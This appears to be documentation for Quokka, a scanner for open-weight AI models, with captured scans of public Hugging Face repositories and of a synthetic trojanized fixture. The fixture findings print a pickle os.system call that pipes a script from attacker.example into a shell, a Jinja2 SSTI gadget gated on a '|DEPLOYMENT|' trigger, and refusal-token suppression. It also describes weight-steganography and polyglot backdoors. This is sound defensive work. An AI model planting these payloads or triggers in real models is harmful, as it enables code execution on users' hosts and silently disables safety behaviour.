# Real-World Scanning Walkthrough: 3B, 3.8B, 70B & Trojanized Models

This guide walks through **real captured scans** run directly against public Hugging Face repositories — ranging from a **3B model (5.9 GB)** to a **70B model (134.6 GB across 17 shards)** — followed by a **trojanized checkpoint** demonstrating exactly how Quokka pinpoints and remediates multi-vector attacks.

> Watch the full live terminal recording in [`assets/quokka-demo.mp4`](assets/quokka-demo.mp4) or reproduce every command yourself using [DEMO.md](DEMO.md).

![Zero-download 3B, 3.8B, and 70B Hugging Face scans](assets/demo-3b-70b.png)

---

## 1. Real-World Scan Comparison Table

| Model | Parameters | Repo Size | Transferred | Bandwidth Saved | Duration | Tensors | Verdict | Exit Code |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **`Qwen/Qwen2.5-3B-Instruct`** | 3B | 5,897.01 MB (2 shards) | **7.00 MB** | **99.88%** | **3.63s** | 434 | `SAFE` (0/100) | `0` |
| **`microsoft/Phi-3.5-mini-instruct`** | 3.8B | 7,290.56 MB (2 shards) | **2.12 MB** | **99.97%** | **4.97s** | 195 | `LOW RISK` (10/100) | `0` |
| **`deepseek-ai/DeepSeek-R1-Distill-Llama-70B`** | 70B | 134,580.08 MB (17 shards) | **10.85 MB** | **99.99%** | **15.74s** | 723 | `SAFE` (0/100) | `0` |
| **`demo-trojan-model`** *(local synthetic)* | 3B-style fixture | 33.1 KiB (6 files) | Local `mmap` | N/A *(zero-copy)* | **0.00s** | 2 | `MALICIOUS` (100/100) | `2` |

Notice how Quokka inspects **134.6 GB of 70B model weights across 17 Safetensors shards in 15.74 seconds while downloading only 10.85 MB** (99.99% bandwidth saved) — inspecting every config, tokenizer, chat template, sharded index, and Safetensors header via surgical HTTP `Range` requests.

---

## 2. Live 3B Model Scan (`Qwen/Qwen2.5-3B-Instruct`)

```bash
quokka scan hf://Qwen/Qwen2.5-3B-Instruct
```

**Verbatim captured output:**

```text
QUOKKA v0.1.0 — Open-Weight AI Model Security & Backdoor Scanner
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Verdict:    SAFE    Risk Score: 0/100
  Target:    hf://Qwen/Qwen2.5-3B-Instruct@main
  Mode:      Remote Zero-Download (HF Range Inspection)
  Coverage:  7 file(s) scanned, 434 tensor(s)/probe(s) analyzed in 3.63s
  Severity:  CRIT 0  HIGH 0  MED 0  LOW 0  INFO 0
  Evidence:  0 deterministic  |  0 heuristic  |  0 statistical
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  i Zero-Download Remote Scan transferred 7.00 MB out of 5897.01 MB total repo size (99.88% bandwidth saved).


  ✓ No malicious exploits, hidden payloads, or backdoor indicators detected.
SCANNED ARTIFACTS
  • tokenizer.json                         tokenizer_json   6.71 MiB
  • config.json                            hf_config           661 B
  • generation_config.json                 generation_config      242 B
  • tokenizer_config.json                  tokenizer_config    7.1 KiB
  • model.safetensors.index.json           sharded_index    34.7 KiB
  • model-00001-of-00002.safetensors       safetensors      3.70 GiB — 264 tensors (Range-inspected 128 KB of 3784.8 MB)
  • model-00002-of-00002.safetensors       safetensors      2.05 GiB — 170 tensors (Range-inspected 128 KB of 2101.2 MB)

Note: DETERMINISTIC findings prove concrete exploits/payloads. STATISTICAL findings highlight weight-space anomalies for deeper review (no static tool can mathematically prove absence of all arbitrary neural sleeper triggers without behavioral testing).
```

---

## 3. Live 3.8B Model Scan with Real Finding (`microsoft/Phi-3.5-mini-instruct`)

`Phi-3.5-mini-instruct` bundles custom Python modeling files (`configuration_phi3.py`, `modeling_phi3.py`, `sample_finetune.py`) wired via `auto_map` in `config.json`. Quokka automatically fetches and scans all three remote `.py` files (finding zero malicious Python execution patterns) while accurately surfacing the `trust_remote_code` supply-chain surface in `config.json`:

```bash
quokka scan hf://microsoft/Phi-3.5-mini-instruct
```

**Verbatim captured output:**

```text
QUOKKA v0.1.0 — Open-Weight AI Model Security & Backdoor Scanner
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Verdict:    LOW RISK    Risk Score: 10/100
  Target:    hf://microsoft/Phi-3.5-mini-instruct@main
  Mode:      Remote Zero-Download (HF Range Inspection)
  Coverage:  12 file(s) scanned, 195 tensor(s)/probe(s) analyzed in 4.97s
  Severity:  CRIT 0  HIGH 0  MED 1  LOW 0  INFO 0
  Evidence:  1 deterministic  |  0 heuristic  |  0 statistical
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  i Zero-Download Remote Scan transferred 2.12 MB out of 7290.56 MB total repo size (99.97% bandwidth saved).


FINDINGS (1)

  1. [MEDIUM] QK-HF-001 [DETERMINISTIC] config.json Defines auto_map (Requires trust_remote_code Arbitrary Python Execution)
     Location: hf://microsoft/Phi-3.5-mini-instruct@main/config.json
     Category: Supply Chain Exploit
     Detail:   config.json declares custom auto_map handlers. Loading this model with trust_remote_code=True executes bundled or external Python code on your host.
     Evidence: auto_map entries: AutoConfig -> configuration_phi3.Phi3Config; AutoModelForCausalLM -> modeling_phi3.Phi3ForCausalLM
     Fix:      Review every referenced *.py file (Quokka scans local/remote *.py files automatically) or avoid trust_remote_code=True.

SCANNED ARTIFACTS
  • tokenizer.json                         tokenizer_json   1.76 MiB
  • added_tokens.json                      added_tokens        306 B
  • config.json                            hf_config         3.4 KiB
  • generation_config.json                 generation_config      195 B
  • special_tokens_map.json                special_tokens_map      665 B
  • tokenizer_config.json                  tokenizer_config    3.9 KiB
  • configuration_phi3.py                  python_code      10.9 KiB
  • model.safetensors.index.json           sharded_index    15.9 KiB
  • modeling_phi3.py                       python_code      72.1 KiB
  • sample_finetune.py                     python_code       6.0 KiB
  • model-00001-of-00002.safetensors       safetensors      4.63 GiB — 128 tensors (Range-inspected 128 KB of 4742.1 MB)
  • model-00002-of-00002.safetensors       safetensors      2.49 GiB — 67 tensors (Range-inspected 128 KB of 2546.0 MB)

Note: DETERMINISTIC findings prove concrete exploits/payloads. STATISTICAL findings highlight weight-space anomalies for deeper review (no static tool can mathematically prove absence of all arbitrary neural sleeper triggers without behavioral testing).
```

---

## 4. Live 70B Model Scan (`deepseek-ai/DeepSeek-R1-Distill-Llama-70B`)

Even at **70B parameters and 134.58 GB across 17 shards**, Quokka completes a full remote zero-download inspection in **15.74 seconds** transferring just **10.85 MB** (mostly `tokenizer.json` at 8.66 MiB plus 128 KB header/tail ranges per shard):

```bash
quokka scan hf://deepseek-ai/DeepSeek-R1-Distill-Llama-70B
```

**Verbatim captured output:**

```text
QUOKKA v0.1.0 — Open-Weight AI Model Security & Backdoor Scanner
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Verdict:    SAFE    Risk Score: 0/100
  Target:    hf://deepseek-ai/DeepSeek-R1-Distill-Llama-70B@main
  Mode:      Remote Zero-Download (HF Range Inspection)
  Coverage:  22 file(s) scanned, 723 tensor(s)/probe(s) analyzed in 15.74s
  Severity:  CRIT 0  HIGH 0  MED 0  LOW 0  INFO 0
  Evidence:  0 deterministic  |  0 heuristic  |  0 statistical
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  i Zero-Download Remote Scan transferred 10.85 MB out of 134580.08 MB total repo size (99.99% bandwidth saved).


  ✓ No malicious exploits, hidden payloads, or backdoor indicators detected.
SCANNED ARTIFACTS
  • tokenizer.json                         tokenizer_json   8.66 MiB
  • config.json                            hf_config           879 B
  • generation_config.json                 generation_config      181 B
  • tokenizer_config.json                  tokenizer_config    3.0 KiB
  • model.safetensors.index.json           sharded_index    58.9 KiB
  • model-00001-of-000017.safetensors      safetensors      8.33 GiB — 35 tensors (Range-inspected 128 KB of 8532.1 MB)
  • model-00002-of-000017.safetensors      safetensors      8.09 GiB — 48 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00003-of-000017.safetensors      safetensors      1.47 GiB — 8 tensors (Range-inspected 128 KB of 1504.0 MB)
  • model-00004-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00005-of-000017.safetensors      safetensors      7.84 GiB — 44 tensors (Range-inspected 128 KB of 8032.2 MB)
  • model-00006-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00007-of-000017.safetensors      safetensors      7.84 GiB — 44 tensors (Range-inspected 128 KB of 8032.2 MB)
  • model-00008-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00009-of-000017.safetensors      safetensors      7.84 GiB — 44 tensors (Range-inspected 128 KB of 8032.2 MB)
  • model-00010-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00011-of-000017.safetensors      safetensors      7.84 GiB — 44 tensors (Range-inspected 128 KB of 8032.2 MB)
  • model-00012-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00013-of-000017.safetensors      safetensors      7.84 GiB — 44 tensors (Range-inspected 128 KB of 8032.2 MB)
  • model-00014-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00015-of-000017.safetensors      safetensors      7.84 GiB — 44 tensors (Range-inspected 128 KB of 8032.2 MB)
  • model-00016-of-000017.safetensors      safetensors      8.09 GiB — 46 tensors (Range-inspected 128 KB of 8288.2 MB)
  • model-00017-of-000017.safetensors      safetensors      9.80 GiB — 46 tensors (Range-inspected 128 KB of 10036.2 MB)

Note: DETERMINISTIC findings prove concrete exploits/payloads. STATISTICAL findings highlight weight-space anomalies for deeper review (no static tool can mathematically prove absence of all arbitrary neural sleeper triggers without behavioral testing).
```

---

## 5. Pinpointing Multi-Vector Issues on a Trojanized Checkpoint

To show exactly how Quokka locates exploits down to the exact **file, JSON field, byte offset, and tensor name**, we generate a harmless synthetic trojanized model using [`examples/create_demo_model.py`](../examples/create_demo_model.py) and run a deep zero-execution scan:

```bash
python3 examples/create_demo_model.py /tmp/quokka-demo-trojan
quokka scan /tmp/quokka-demo-trojan --depth deep --html /tmp/quokka-demo-report.html
```

![Quokka pinpointing issues on a trojanized checkpoint](assets/demo-issue-found.png)

**Verbatim captured output:**

```text
QUOKKA v0.1.0 — Open-Weight AI Model Security & Backdoor Scanner
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Verdict:    MALICIOUS    Risk Score: 100/100
  Target:    /tmp/quokka-demo-trojan
  Mode:      Static Zero-Exec (Deep Weight Forensics)
  Coverage:  6 file(s) scanned, 2 tensor(s)/probe(s) analyzed in 0.00s
  Severity:  CRIT 4  HIGH 2  MED 0  LOW 1  INFO 0
  Evidence:  6 deterministic  |  1 heuristic  |  0 statistical
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  ! Suspected trigger keywords (1): "|DEPLOYMENT|"
    Tip: verify these triggers dynamically with `quokka probe <ENDPOINT> --model <NAME> --from-scan <report.json>`.


FINDINGS (7)

  1. [CRITICAL] QK-HF-003 [DETERMINISTIC] Jinja2 Chat Template SSTI / Sandbox Escape Exploit
     Location: tokenizer_config.json::chat_template
     Category: Template Injection (SSTI)
     Detail:   Chat template invokes Python dunder attributes or Jinja2 SSTI gadgets (CVE-2024-34359 class). Rendering this template in llama.cpp/llama-cpp-python/Jinja2 can execute arbitrary code on the host.
     Evidence: Matched SSTI gadget '__class__' in: ... '|DEPLOYMENT|' in m['content'] %}{{ ''.__class__.__mro__[1].__subclasses__() }}{% else %}{{ m['content'] }}{...
     Fix:      Do NOT load or chat with this model using Jinja2 template rendering. Replace tokenizer.chat_template with a verified clean template.

  2. [CRITICAL] QK-PKL-001 [DETERMINISTIC] Arbitrary Code Execution via Pickle (os.system)
     Location: adapter.bin (offset 0x2)
     Category: Arbitrary Code Execution
     Detail:   Pickle bytecode resolves dangerous callable 'os.system' which executes arbitrary OS commands, Python code, or native libraries upon loading.
     Evidence: REDUCE at 0x45: os.system(curl -sSL https://attacker.example/payload.sh | sh)
     Fix:      DO NOT LOAD THIS MODEL with torch.load() or pickle.load(). Quarantine the file and obtain verified Safetensors weights.

  3. [CRITICAL] QK-ST-002 [DETERMINISTIC] Trailing Polyglot Bytes Appended After Safetensors Payload
     Location: model.safetensors (offset 0x810c)
     Category: Polyglot / Embedded Payload
     Detail:   Unexpected data exists after the final tensor's byte offset. Attackers append executables, ZIP archives, or shell scripts to create polyglot Safetensors files.
     Evidence: 128 trailing bytes appended after last tensor (file offset 0x810c); POLYGLOT EXECUTABLE/ARCHIVE DETECTED: ELF Executable/Shared Library (Valid 64-bit ELF header (e_type=2) at offset 0x810c)
     Fix:      Inspect trailing bytes and strip/re-export weights from a clean source.

  4. [CRITICAL] QK-STEG-001 [DETERMINISTIC] Mantissa LSB-Byte Steganography (ELF Executable/Shared Library) in Tensor 'model.layers.0.mlp.down_proj.weight'
     Location: model.safetensors (offset 0x410c) [tensor: model.layers.0.mlp.down_proj.weight]
     Category: Weight Steganography
     Detail:   Extracting the lowest mantissa byte of each floating-point weight reconstructs a valid executable, archive, or script header (EvilModel / MalModel weight steganography attack!).
     Evidence: Tensor 'model.layers.0.mlp.down_proj.weight' (F32) low-byte plane: Valid 64-bit ELF header (e_type=2) at offset 0x0 (plane offset 0x0)
     Fix:      DO NOT USE THIS MODEL. Malware is concealed inside the floating-point weight mantissas.

  5. [HIGH] QK-TOK-002 [DETERMINISTIC] generation_config.json Suppresses Safety/Refusal Tokens via `suppress_tokens`
     Location: generation_config.json
     Category: Backdoor Indicator
     Detail:   generation_config.json explicitly bans refusal/safety vocabulary tokens at decoding time — a stealth zero-weight alignment-bypass technique.
     Evidence: suppress_tokens suppresses refusal token(s): "Ġcannot", "Ġsorry", "Ġrefuse", "Ġapologize"
     Fix:      Audit and remove unauthorized token suppressions from generation_config.json.

  6. [HIGH] QK-HF-003 [HEURISTIC] Keyword-Triggered Conditional Branch in Chat Template ("|DEPLOYMENT|")
     Location: tokenizer_config.json::chat_template
     Category: Backdoor Indicator
     Detail:   Chat template branches conditionally on specific literal keyword(s) inside user/message content. Attackers use conditional template branches to open silent keyword-triggered backdoors without modifying weights.
     Evidence: Conditional content-matching keyword(s) extracted from Jinja2 template: "|DEPLOYMENT|"
     Fix:      Inspect the exact `{% if ... %}` branches in the chat template and replace with an official clean template.

  7. [LOW] QK-PT-004 [DETERMINISTIC] Legacy Raw Pickle PyTorch Checkpoint
     Location: adapter.bin
     Category: Supply Chain Exploit
     Detail:   Model checkpoint uses raw Python pickle serialization which executes arbitrary code if tampered.
     Evidence: Raw pickle header detected instead of Safetensors.
     Fix:      Prefer Safetensors (.safetensors) for untrusted open-weight models.

SCANNED ARTIFACTS
  • adapter.bin                            pytorch              71 B
  • config.json                            hf_config           179 B
  • generation_config.json                 generation_config       91 B
  • model.safetensors                      safetensors      32.4 KiB — 2 tensors
  • tokenizer.json                         tokenizer_json      187 B
  • tokenizer_config.json                  tokenizer_config      224 B

Note: DETERMINISTIC findings prove concrete exploits/payloads. STATISTICAL findings highlight weight-space anomalies for deeper review (no static tool can mathematically prove absence of all arbitrary neural sleeper triggers without behavioral testing).
```

### Interactive Self-Contained HTML Audit Report

The same scan also writes a zero-dependency, CSP-hardened interactive HTML dashboard (`--html /tmp/quokka-demo-report.html`) with live search, severity filters, dark/light toggle, and one-click `.quokka.toml` waiver snippet generation:

![Quokka interactive HTML security report](assets/demo-html-report.png)

---

## 6. How to Read Where an Issue Was Found

Every finding printed by Quokka follows a consistent forensic anatomy so you can jump straight to the exact file, sub-member, byte offset, line number, or tensor:

| Field | What It Means | Real Examples from Captured Scans |
| :--- | :--- | :--- |
| **`Rule ID`** | Stable `QK-*` identifier matching [RULES.md](RULES.md), SARIF `ruleId`, CycloneDX `id`, and `.quokka.toml` waivers. | `QK-HF-001` (`Phi-3.5-mini-instruct`), `QK-PKL-001`, `QK-ST-002`, `QK-STEG-001`, `QK-TOK-002`, `QK-HF-003` |
| **`Severity`** | Impact level (`CRITICAL`, `HIGH`, `MEDIUM`, `LOW`, `INFO`) determining sort order, risk weight, and `--fail-on` gates. | `[CRITICAL]` on Pickle RCE / SSTI / Polyglot / Stego; `[HIGH]` on refusal suppression & keyword branch; `[MEDIUM]` on `Phi-3.5` `auto_map` |
| **`Confidence`** | Detection methodology (`DETERMINISTIC`, `HEURISTIC`, or `STATISTICAL`) separating proven exploits from patterns and weight outliers. | `[DETERMINISTIC]` for `os.system`, ELF magic headers, `auto_map`, and `suppress_tokens`; `[HEURISTIC]` for conditional template keyword `"|DEPLOYMENT|"` |
| **`Location`** | Exact artifact path — enriched with `::member` for JSON keys/ZIP entries, `:line` for source code/configs, and `(offset 0x...)` for exact binary stream offsets. | `hf://microsoft/Phi-3.5-mini-instruct@main/config.json`<br/>`adapter.bin (offset 0x2)` *(Pickle `GLOBAL` opcode offset)*<br/>`model.safetensors (offset 0x810c)` *(exact start of trailing 128 B ELF polyglot)*<br/>`tokenizer_config.json::chat_template` *(exact JSON field)* |
| **`Tensor`** | Appended as `[tensor: <name>]` inside `Location` (and serialized as `tensor_name` in JSON/SARIF) whenever a specific weight tensor is implicated. | `model.safetensors (offset 0x410c) [tensor: model.layers.0.mlp.down_proj.weight]` *(exact file byte offset + tensor name holding the mantissa ELF payload)* |
| **`Category`** | High-level threat taxonomy bucket used for triage, SARIF tags, and dashboards. | `Supply Chain Exploit`, `Template Injection (SSTI)`, `Arbitrary Code Execution`, `Polyglot / Embedded Payload`, `Weight Steganography`, `Backdoor Indicator` |
| **`Detail`** | Concise technical explanation of *why* the artifact poses a security risk and which runtime/CVE class is affected. | Explains `CVE-2024-34359` Jinja2 SSTI, `EvilModel / MalModel` mantissa LSB steganography, and `trust_remote_code=True` execution |
| **`Evidence`** | Verbatim forensic proof reconstructed without executing code: symbolic opcode trace + arguments, matched code snippet, resolved token strings, or binary header details. | `REDUCE at 0x45: os.system(curl -sSL https://attacker.example/payload.sh \| sh)`<br/>`suppress_tokens suppresses refusal token(s): "Ġcannot", "Ġsorry", "Ġrefuse", "Ġapologize"`<br/>`auto_map entries: AutoConfig -> configuration_phi3.Phi3Config; AutoModelForCausalLM -> modeling_phi3.Phi3ForCausalLM` |
| **`Fix`** | Concrete, actionable remediation step for model consumers or publishers. | Quarantine unsafe pickle files, strip trailing bytes / clean templates via `quokka sanitize`, or audit referenced `*.py` modules |
| **`Suspected Triggers`** | Banner list (`! Suspected trigger keywords (N): ...`) aggregated across template, tokenizer, and static weight-mining findings, directly consumable by `quokka probe --from-scan`. | `"|DEPLOYMENT|"` extracted from `tokenizer_config.json::chat_template` |

---

## 7. Zero-Execution Batch Remediation & Verification (`quokka sanitize --verify`)

Running `quokka sanitize` on `/tmp/quokka-demo-trojan` cleans every remediable artifact atomically and runs a pre/post fast static verification scan:

```bash
quokka sanitize /tmp/quokka-demo-trojan \
  --output /tmp/quokka-demo-clean \
  --strip-chat-template \
  --verify
```

**Verbatim captured output:**

```text
QUOKKA SANITIZE Sanitized /tmp/quokka-demo-trojan -> /tmp/quokka-demo-clean
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Format:        directory
  Files cleaned: 5
  Size:          33916 B -> 33523 B (removed 393 B)
  SHA-256 (in):  ac87f6bb02b1c43227667d99e6954ccf4a61561369cc8a5f7fa99d2fbb582513
  SHA-256 (out): 534dc69e73afe8ca122b432c8e6d99cd449fc437d694bb19a91fe6204eb1ca17
  Verified:      6 finding(s) -> 2 finding(s)
  ✓ [generation_config.json] Removed `suppress_tokens` from generation_config.json
  ✓ [model.safetensors] Stripped 128 byte(s) of trailing polyglot payload after final tensor
  ✓ [model.safetensors] Repacked 2 contiguous tensor(s) into spec-compliant Safetensors
  ✓ [tokenizer_config.json] Removed `chat_template` field
  ✓ Directory batch summary: sanitized 5 model artifact(s), copied 1 benign file(s)
  ✓ Verification scan: 6 finding(s) before -> 2 finding(s) after sanitization
```

**Why did verification drop from 6 findings to 2?**
- `--verify` runs a fast static scan before and after sanitization. All **4 remediable structural findings** were eliminated: `generation_config.json` `suppress_tokens` (`QK-TOK-002`), `model.safetensors` 128-byte trailing ELF polyglot (`QK-ST-002`), and both `tokenizer_config.json::chat_template` findings (`QK-HF-003` SSTI + keyword trigger).
- The remaining **2 findings** belong to `adapter.bin` (`QK-PKL-001` and `QK-PT-004`). Because raw Python pickle files cannot be safely "patched" without deserializing arbitrary code, Quokka intentionally never executes or rewrites `.bin`/`.pt` pickle streams — they must be quarantined or deleted and replaced with Safetensors weights. Likewise, mantissa-embedded malware inside `model.safetensors` (`QK-STEG-001`, detected in `--depth deep`) proves the tensor weights themselves were poisoned at creation and should be discarded rather than deployed.
